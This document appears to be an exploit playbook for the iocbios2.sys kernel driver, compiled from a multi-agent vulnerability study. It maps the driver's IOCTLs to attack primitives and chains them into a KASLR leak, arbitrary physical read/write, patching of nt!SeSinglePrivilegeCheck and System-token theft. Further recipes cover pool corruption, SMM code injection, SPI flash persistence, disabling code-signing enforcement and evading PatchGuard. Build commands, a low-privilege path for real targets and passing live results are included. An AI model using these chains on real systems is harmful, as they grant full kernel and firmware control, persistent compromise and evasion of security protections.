# iocbios2.sys — Weaponization Playbook (compiled from the 26-agent swarm)

Artifacts:
- `ioc_weaponize.c` / `ioc_weaponize.exe` — live proof-of-weaponization suite (built with mingw-w64).
- `run1/` — WinPE/QEMU run directory and `HAVOC.TXT` output.
- `../COMPILED_REPORT.md` — consolidated findings and corrections.
- `../<agent>/findings.md` — 26 specialist reports with full evidence.

Target: `iocbios2.sys` 6.5.4.1 (numeric 6.5.1.4), `\\.\iocbios2`, 22 handled IOCTLs (all METHOD_BUFFERED, FILE_ANY_ACCESS, device type `0x89FF`).
Gate: `SeSinglePrivilegeCheck(SeAuditPrivilege 0x15 OR SeSystemEnvironmentPrivilege 0x16, Irp->RequestorMode)` on all IOCTLs except `0x89FF2004`.
Device SDDL: `O:BAG:SYD:(A;;0x1201bf;;;WD)(A;;FA;;;SY)(A;;FA;;;BA)(A;;0x1200a9;;;RC)S:AI(ML;;NW;;;LW)` — Everyone can open; LowBox/AppContainer fails CreateFile.

---

## 1. Weaponization primitives (corrected ground truth)

| Primitive | Exact wire/limits | Weaponization use |
|---|---|---|
| `0x89FF2004` | no gate; returns `0x06050104` | fingerprint / version |
| `0x89FF2444` | in: `{u64 cpumask, u32 msr0..3}` (24 B); out 0x818: `values[slot][cpu]` @ `0x18 + 8*(slot*64+cpu)`, bitmask @+0x10 | **KASLR** (`LSTAR-0x3AEC80`, `CSTAR-0x3AE7C0`), KPCR via `GS_BASE 0xC0000101`, user TEB via `KERNEL_GS_BASE 0xC0000102`, STAR/FMASK/EFER/APIC_BASE, per-CPU TSC timing oracle. Allow-list verdict overwritten with success/0x818. |
| `0x89FF2450` | in `{u32 sel 0..11, u32 len}`, out len; `base=(qword cfg 00:00.0@0x48 & 0x7FFFFF8000)+offset[12]`, MmMapIoSpace; fast path ≤64 KiB; offsets 0x5948,0x5E04,0x5918,0x5990,0x59A4,0x59A0,0x5998,0x59C2,0x5E08,0x5994,0x5DA4,0x5DA0 | non-destructive physical read. Rebase MCHBAR → arbitrary PA read (set base=(PA-0x5918)&~0x7FFF, sel2, length offset+len). |
| `0x89FF2454` | in `{u32 sel, u32 len, data[len]}`; only sel `{3,4,5,9,10,11}` write (offsets 0x5990,0x59A4,0x59A0,0x5994,0x5DA4,0x5DA0); sel `{0,1,2,6,7,8}` fail 0xC0000022; out4 status | arbitrary physical write after MCHBAR rebase; do RMW with sel3 offset 0x5990. |
| `0x89FF2488` / `0x2484` | one byte OUT only (no IN); in 23 B: `port u16@+4`, `val u8@+6`; 0x2488 out4, 0x2484 out8; Info=OutLen | CF8/CFC PCI config writes (CF8 latch on QEMU i440fx needs dword via helper), CMOS RTC 0x70/0x71, APM SMI 0xB2, PM1_CNT S5/S3, reset CF9/0x64/0x92, EC serial. |
| `0x89FF2018` / `0x201C` | `{u32 size, u8 port, u8 val, data[size]}`; 0x2018 maps 0xC00 cached 32-bit PA, writes data, OUTs, reads back (clobbers RAM); 0x201C write-only; `0x248C` sets 32-bit PA; hidden OUT port=Request[4], val=Request[5]; >0xC00 mapping overflow, safe window `npages*0x1000-(PA&0xFFF)` 0xC00..0x1BFF | 32-bit physical write (0x248C+0x201C), ROM/MMIO read, HPET priming, MSI route, 32-bit PA truncation. |
| `0x89FF2460` | in `{u32 base among 12 HPET addrs, u32 size}`; out size; unbounded length; overflow of SystemBuffer | HPET/LAPIC physical read (0x101000 spans LAPIC 0xFEE00000); pool overflow (HPET MMIO content); Info=size -> unclamped user-buffer overrun. |
| `0x89FF2464` | in `{u32 base among 4 (0xFED00010/1010/2010/3010), u32 size, data}` | HPET timer/FSB MSI program; long write to LAPIC; pool write; Info=size>OutLen overrun; race target. |
| `0x89FF2424` / `0x2440` / `0x2430` | 46-entry allow-list at `.rdata 0x1400041A0`; 0x2424 RMW `new=value|(old&~mask)`, direct with mask=~0; 0x2440 per-CPU mask; 0x2430 direct; 0x2424/0x2440 skip only 0x150 OC filter | TSC 0x10, MISC_ENABLE 0x1A0, PERF_CTL 0x199, HWP 0x774, turbo 1AD-1AF, RAPL 610/638/640, uncore 620, PMU 38D/38F/30A/30B, OC mailbox 0x150. 0x2440 faulting RMW writes uninit stack qword. |
| `0x89FF245C` | no OutLen check, Info=8, writes zero bytes; input byte 4=0x11 triggers ExNotifyCallback(arg1=1,arg2=0) | callback trigger / user-buffer overrun (OutLen<8) / InLen=7 OutLen<=7 leaks 1 stale byte. |
| `0x89FF2018` slack read (InLen=OutLen=S, size=S) leaks 6 bytes past SystemBuffer; SMIR DPC block recycling leaks `KADPC.DeferredRoutine=0x140003030` (driver base) and pool ptrs | driver KASLR/pool disclosure. |
| `0x89FF242C` | returns low32 `MmGetPhysicalAddress(transfer buffer)` + R/W flag | <4 GiB contiguous allocator PA oracle. |
| `0x89FF2420` | faulting RDMSR returns constant `0x15` (LUID stack alias), not stack/KASLR | MSR existence/status oracle. |
| `0x89FF2458` / `0x244C` | PCI cfg slice: bus = MSR 0x300 byte1, dev 0x0A/0x1E, off 0xD8/0xE8; 0x2458 sel0 dead; HAL failures ignored; 0x2450/54 failure uses input qword as base | PCI config oracle / bus manipulation. |

## 2. Primary weaponized chain (implemented in `ioc_weaponize.c`)

1. **Recon**: open `\\.\iocbios2`, `0x2004` version, read MCHBAR at `00:00.0@0x48` via `0x244C` sel0.
2. **KASLR leak**: `0x2444` cpumask=1 with MSRs `{0xC0000082 LSTAR, 0xC0000083 CSTAR, 0xC0000101 GS_BASE, 0xC0000102 KERNEL_GS_BASE}`; `nt_base = LSTAR - 0x3AEC80` (verify `CSTAR - 0x3AE7C0` matches; KPTI shadow RVA 0x995180 fallback). `GS_BASE` gives KPCR VA.
3. **MCHBAR rebase**: write host-bridge config `0x48/0x4C` to `base|1` using `0x2488` data byte OUTs to `CFC..CFF` after latching `CF8` (PortHelper dword latch on QEMU i440fx; real hardware accepts byte CF8 writes). Alternative on UEFI/q35: write the ECAM dword at `ECAM+0x48` via `0x248C+0x201C`. Verify with `0x244C` sel0.
4. **Arbitrary physical R/W**:
   - read: `base=(PA-0x5948)&~0x7FFF`, sel0, len=`(PA-base-0x5948)+size` (≤64 KiB chunks); `0x2450`.
   - write: `base=(PA-0x5990)&~0x7FFF`, sel3; read prefix via `0x2450` sel3, patch data, write via `0x2454` sel3; verify readback.
5. **VA→PA translation** using CR3 from PortHelper (`PH_REGS`) and driver `0x2450` reads of 4-level page tables; handle LA57, 1 GiB/2 MiB pages.
6. **Kernel data chain**:
   - `PsInitialSystemProcess` at `nt_base+0xCFB420` -> System `_EPROCESS`; verify `ImageFileName+0x5A8 = "System"`, read `Token+0x4B8`.
   - KPCR leaked via `GS_BASE`; `KPCR+0x188` = KPRCB.CurrentThread -> `_KTHREAD`; `KTHREAD+0x220` = `_EPROCESS`; verify `UniqueProcessId+0x440` == current PID.
7. **Data-only gate bypass (new)**: save `KTHREAD.PreviousMode+0x232`; disable SeAudit+SeSystemEnvironment (`0x2420` then fails 1314); write `PreviousMode=0` via `0x2454`; `0x2420` now succeeds; restore byte and privileges. `SePrivilegeCheck` 19041 RVA 0x5E4C10 returns TRUE immediately for PreviousMode=0 (`test r8b,r8b; je`).
8. **Gate patch proof**: read/patch/restore `nt!SeSinglePrivilegeCheck` (`nt_base+0x5E4B30`) bytes `48 8b c4` → `b0 01 c3` via `0x2454`; verify readback; restore.
9. **SSDT target read**: `KiServiceTable` RVA `0xB97D0`, syscall 0x151 (`NtQueryIntervalProfile`) live entry expected `0x05DC7000`. Optional weaponization: one dword write redirects syscall via raw `call rax` (CFG-free); restore after use.
10. **HPET / CMOS / pool recon**: `0x2460` 0x400 HPET read; `0x2488` CMOS write/restore; `0x2018` slack leak probe; final MCHBAR restore + readback verify.

## 3. Additional weaponization recipes not in the primary proof

### A. Transient `SeSinglePrivilegeCheck` patch + token swap (existing PoC)
Patch `nt+0x5E4B30` bytes `48 8b c4` → `b0 01 c3` via 0x248C+0x201C or 0x2454; use any gate IOCTL without SeAudit; swap own/child `_EPROCESS.Token` (+0x4B8) to System token; restore. Proven on real 19041 WinPE baseline. Additionally, the patch satisfies 199 nt call sites including EFI-variable/boot-entry/load-driver/shutdown/time checks (inferred).

### B. 0x2460 → 0x2464 TOCTOU arbitrary 64-bit physical write
`0x2464` sizes its second pool buffer from input size, then re-reads it after allocation and consumes the physical address from the pool buffer before `IocWritePhysicalRange`. Run a concurrent `0x2460` HPET-read with small SystemBuffer and large size to overflow into the adjacent live `0x2464` pool block:
- overwrite size -> arbitrary-length pool overflow (`memcpy_s(v71+0xC, 0x4000, ...)`).
- overwrite PA in `v71[0]` during the attacker-sized memcpy -> arbitrary 64-bit physical write, bypassing the 4-base HPET allowlist.
Deterministic Unicorn interleaving proof; race window ~168/310 instructions in 0x201C path; real-kernel probability test remains.

### C. Shaped 0x2460 pool overflow / forged POOL_HEADER
- Exact 19041.1 allocation: SystemBuffer = `ExAllocatePoolWithQuotaTag(PoolType=0x204 NonPagedPoolNxCacheAligned, N=max(InLen,OutLen), tag 'Io  ')`. Raw block `B=align16(N+0x50)`, returned `P` 0x40-aligned, pad 0..0x30, next raw header at `P+d`, `d=B-pad-0x10`.
- Overflow bytes are HPET MMIO registers; prime `0xFED00000+{0xF0,0x110,0x130,0x150}` with arbitrary 64-bit qwords via `0x248C+0x201C` (0xFED00000 mapped cached? 0x201C maps MmNonCached 0xC00; works) or `0x2464`; freeze main counter with HPET general config bit0=0.
- QMP real-kernel layout observed: SystemBuffer physical 0x136a0e40, raw header 0x136a0e30, BlockSize=0x60, PoolType=0x0a, Tag='Io  ', page grid first_off=0x50; overflow overwrote next raw headers.
- Recipe: choose `N=0xD0` (B=0x120), single selector `0xFED00010` or `0xFED00000` aligns crafted HPET qword at next raw POOL_HEADER for both pad phases. Forge `BlockSize=0x60`, `PoolType=0x02`, tag; when victim freed, ExFreePoolWithTag inserts a fake 0x600-byte block; follow-up 0x2454/0x2464 request with size ~0x5e0 or N=0x5b0 SystemBuffer overlaps 5+ blocks → controlled overlapping-pool write. Emulator-proven; live forged-free execution pending.
- Also `0x2460` Info=size is copied to user output without clamp: OutLen=8 / size=0x300 writes 0x300 bytes into a 16-byte caller buffer (live QEMU proof); size=1 MB/outlen=8 bugchecks 0x50.

### D. MSR / hardware weaponization
- `0x2444` real WinPE values: LSTAR=0xfffff807061bec80, CSTAR=0xfffff807061be7c0, STAR=0x0023001000000000, FMASK=0x4700, EFER=0xd01, per-CPU GS_BASE fffff8070582d000 / ffff9d01217a8000, KERNEL_GS_BASE user TEBs 0x3cf6e39000 / 0x1244af5000.
- Writes are allow-list-only; patch `.rdata` allowlist entry at RVA 0x41A0 or `IocMsrIndexIsAllowed` RVA 0x70A0 via physical write to unlock LSTAR/SFMASK/STAR/KERNEL_GS_BASE/SPEC_CTRL/CET/DEBUGCTL.
- Before allowlist patch: TSC 0x10 (per-CPU clock/QPC skew), MISC_ENABLE 0x1A0 (XD_DISABLE bit34, TURBO_DISABLE bit38, LIMIT_CPUID bit22, EIST/MWAIT/L3/prefetch), PERF_CTL 0x199, HWP 0x774, turbo 0x1AD-1AF, power 0x610/638/640, uncore 0x620, PMU 0x38D/38F/30A/30B, OC mailbox 0x150 (all 720 command triples via 0x2424 vs 116/720 via 0x2430). OC voltage encoding: `0x8000_0P_11_<round(mV*1.024)<<21>`.
- `0x2440` faulting RDMSR in RMW writes an uninitialized stack qword to the target MSR (IRQL2, per-CPU).

### E. Firmware / SMM / persistence
- **Live q35 SMM proof:** driver-only ECAM 0xB0000000 read, SMRAMC `0:0.0+0x88`/legacy `0x9D`=0x0A, ESMRAMC 0x9E=0x38, PMBASE 0x600; write 0x4A to open SMRAM; patch SM entry 0xA8000 with 16-bit stub 0xA9000; close SMRAM; `0x2488` OUT 0xB2; reopen -> SMM wrote marker 0x42 at SMRAM 0xB0000.
- **SPI flash:** set BIOS_CNTL (`0:31.0+0xDC`) BIOSWE bit; use 0x201C/0x2450 to program PCH SPIBAR HSFSTS/FADDR/FDATA; check FLOCKDN/PRx/WPD/BootGuard. Persistence across reinstall/reboot.
- **ACPI/NVS/ESRT/EFI variables:** 0x2450/0x2454 physical access; `SeSinglePrivilegeCheck` patch also passes NtSetSystemEnvironmentValueEx. CMOS RTC via 0x70/0x71 persists on coin cell.
- **Availability:** 0xCF9 reset, KBC 0x64/0xFE, ACPI PM1_CNT S5/S3, TCO watchdog, IOAPIC/xAPIC MSI/NMI/SMI.

### F. Ports / PCI / DMA
- Byte OUT to 0xCF8/0xCFC writes any PCI config dword on real hardware; on QEMU i440fx CF8 requires dword latch first. ECAM via 0x248C+0x201C is alternative.
- 0x2450/0x2454 offsets only 12; use rebased MCHBAR + sel2/3 and ≤64 KiB chunks; live sweep: 0x2450 up to 1.5 MB succeeded at PA 0x5948, 2 MB failed; 0x2460 16 MB succeeded.
- DMA recipes: enable bus master, reprogram BAR, descriptor rings for e1000/virtio/AHCI/XHCI/NVMe/HD-audio; MSI-X table pointer -> DWORD write; clear VT-d TE/root tables via physical R/W.
- e1000 at q35 dev 0x0A: live ECAM read 0xB0050000 = 0x100e8086; 0x2458 sel1 writes cfg 0xD8 and 0x244C sel1 readback exact.

### G. Side channels / hardware effects
- `0x2444` per-CPU DPC timing oracle: slot 0=TSC gives cross-CPU latency; `InterruptTimeMs` + Tsc header.
- HPET main counter 0xFED000F0 / timers via 0x201C/0x2464; RTC via 0x70/0x71; TSC writes via MSR 0x10.
- LAPIC page 0xFEE00000 reachable by 0x2460 len 0x101000 or 0x2464 long write; IOAPIC 0xFEC00000; reprogram redirection/MSI.
- 0x2464 0x108 payload at 0xFED00010 programs HPET GEN_CONF/MAIN_CNT/T0_CFG/T0_COMPARATOR/T0_FSB_ROUTE (arbitrary MSI address/data).

### H. Sibling XtuAcpiDriver (\\.\AcpiCtl)
- XtuAcpiDriver.sys v4.0.1.3 (ACPI\INT3394) has the same SeAudit/SeSystemEnv gate; 17 IOCTLs `0x222000..0x222058`.
- `0x222034 CONTROL_DEVICE_READ` (4-byte index -> `{status,value}`) has no extra check; `0x222038 CONTROL_DEVICE_WRITE` needs SeAudit; attacker DWORDs forwarded into ACPI `CDRD`/`CDWR`/`GACI`/`GDSV`/`GXDV`/`GSCV`/`GSCB`/`IVER`/`SDSP`/`TSDD`/`VSDD`/`FSDD` via `IOCTL_ACPI_EVAL_METHOD 0x32C004`. If iocbios2 is patched/blocklisted, this sibling remains.
- XtuService.exe runs LocalSystem from `SysWOW64`, enables SeAudit/SeSystemEnv/SeShutdown, opens both `\\.\IOCBIOS2` and `\\.\AcpiCtl`, exposes WCF named pipes (`IXtuTuning` etc.) — confused deputy; WCF pipe ACL needs runtime check.
- iccwdt.sys v11.7.0.1000 (`ACPI\INT3F0D`, SYSTEM-only DACL) key-gated watchdog IOCTLs 0x32E000..1C.

## 4. Mitigations and target notes
- **PatchGuard/HVCI:** prefer data-only writes (`_EPROCESS.Token+0x4B8`, `Protection+0x87A`, `KTHREAD.PreviousMode+0x232`). Text patch `SeSinglePrivilegeCheck` should be transient or use a PatchGuard-safe driver text target. `MiCrcStillIntact`/`MiProcessCrcList` detect image CRC; KPP bugcheck call sites include nt+0x386700/0x392d1b.
- **SMEP/SMAP:** irrelevant for kernel system-buffer operations; can be bypassed via PTE U/S=0 alias using physical write. **CET:** 19041 body may lack endbr64; CFG matters for HalDispatchTable dispatch (`_guard_dispatch_icall` RVA 0x3A63E0). SSDT `KiSystemServiceRepeat` calls resolved target directly (no CFG) — better trigger.
- **KASLR:** broken by 0x2444. **Secure Boot:** signed driver unaffected. **DSE:** `ci.dll!g_CiOptions` RVA 0x38378 can be zeroed via physical write (HVCI caveat). **Blocklist:** May-2026 MS vulnerable-driver blocklist XML 10.0.29545.0 has zero iocbios2 entries. **DeviceGuard/HVCI:** iocbios2 is HVCI-clean W^X/CFG; physical writes to page tables/text need SLAT/HVCI considerations.
- **Authenticode identity:** both packaged payloads code-identical; use PE Authenticode hash SHA256 `BDEB3662...` / SHA1 `CE983C44...`, not file hash (38688 vs 38064 bytes). Modern install path `%12%\iocbios2.sys` via `xtucomponent.inf` service `XTUComponent` (demand) + `XTU3SERVICE` LocalSystem in SysWOW64; pre-RS3 installer creates auto-start `iocbios2` service.

## 5. Running the weaponization suite
```
cd ioc_vuln_poc/weaponization/weaponized_exploit
x86_64-w64-mingw32-gcc -O2 -static -o ioc_weaponize.exe ioc_weaponize.c -ladvapi32
```
Inject `ioc_weaponize.exe` as `IOCEXP.EXE` and `porthelper.sys` as `PORTHELP.SYS` into a copy of `boot/iocdata_base.raw`; boot `dynamic-qemu-runner/build/winpe_exp_crlf.iso` with `-machine pc` (i440fx) or `-machine q35` (ECAM). `startnet_exp.cmd` loads iocbios2, PhysHelper, PortHelper and runs `IOCEXP.EXE` with stdout redirected to `HAVOC.TXT`.

For a low-privilege real target without PortHelper:
1. Obtain SeAuditPrivilege (LocalService/NetworkService token or XtuService confused deputy).
2. Use `0x2444` for KASLR/KPCR.
3. Get MCHBAR via `0x244C` sel0; rebase via driver-only CF8/CFC byte OUTs (real hardware) or ECAM using `0x248C+0x201C` (find ECAM base from ACPI MCFG/PCIEXBAR 00:00.0@0x60 via 0x2450 physical read).
4. Use 0x2450/0x2454 for physical R/W; get CR3 from `0x2444`? (not available; scan physical memory for nt base/EPROCESS, or leak KPRCB/KPCR and walk page tables using `KPCR.KernelDirectoryTableBase` at KPCR+0x9000 per kernel-targets) — note KPRCB.KernelDirectoryTableBase +0x8E80 = KPCR+0x9000 can replace PortHelper CR3.
5. Use `_EPROCESS` scanning or KPCR→CurrentThread→Process once VA translation available; write Token/PreviousMode/gate patch; restore.


## 6. Live weaponization result (run21, failures=0)

`HAVOC_RESULT.txt` / `run21/HAVOC.TXT` records a full live WinPE 19041.1/QEMU run:

| Test | Live result |
|---|---|
| `0x2488` single-byte OUT | CMOS[0x3f] write 0x5A, readback, restore 0x00 — PASS |
| `0x2444` unrestricted RDMSR | LSTAR/CSTAR → nt_base, KPCR (GS_BASE), user TEB (KERNEL_GS_BASE) — PASS |
| MCHBAR rebase + `0x2450`/`0x2454` | selftest reads at base 0 / 0x10000000 / 0x119d0000; read System `_EPROCESS.Token` at PA `0x7e05d040+0x4b8` via `0x2450` matched; wrote/verified via `0x2454`; MCHBAR restored — PASS |
| Kernel text patch | `nt!SeSinglePrivilegeCheck` found at PA `0x12de4b30`, patched `48 8b c4` → `b0 01 c3` via `0x2454`, verified, restored — PASS |
| Data-only token escalation | custom-SID suspended child EPROCESS found (`ioc_exp.exe`, PID), token read via `0x2450`, overwritten with System token via `0x2454`, resumed child saw S-1-5-18 (exit 0) — PASS |
| `0x2018` pool slack | S=0x38 repeated calls leaked pool pointers in last 8 bytes — PASS |
| PreviousMode live bypass | KPCR `0xfffff80658f42000` → CurrentThread → EPROCESS PID 1192 → PreviousMode=0x01 at PA `0x574ee2b2`; disabled SeAudit+SeSystemEnv (`0x2420` err 1314); wrote `PreviousMode=0` via `0x2454`; `0x2420` ok=1 err=0 with privileges disabled; restored 0x01 — PASS |

**Live operational caveat:** `MmMapIoSpace` fails for physical ranges that include the current page-table page(s) (observed CR3 page `0x20292000` and adjacent `0x20293000` fail in PhysHelper `maptest`/read while `0x20291000` succeeds). Consequences: `0x2450` page-table-walk reads can fail depending on the 32 KiB window; use `PhysHelper FINDPROC`/`SCAN` on data pages, a helper `MmGetPhysicalAddress` (fixed PortHelper `0x930`), or the `0x248C+0x201C` fallback for ≤4 GiB short writes. Our suite falls back automatically where needed.

`porthelper_fixed.c/.sys` in this directory replaces the original `PH_IOCTL_PA` (0x921, method-neither ABI returning 0/hanging) with method-buffered `0x930` backed by `MmGetPhysicalAddress`.
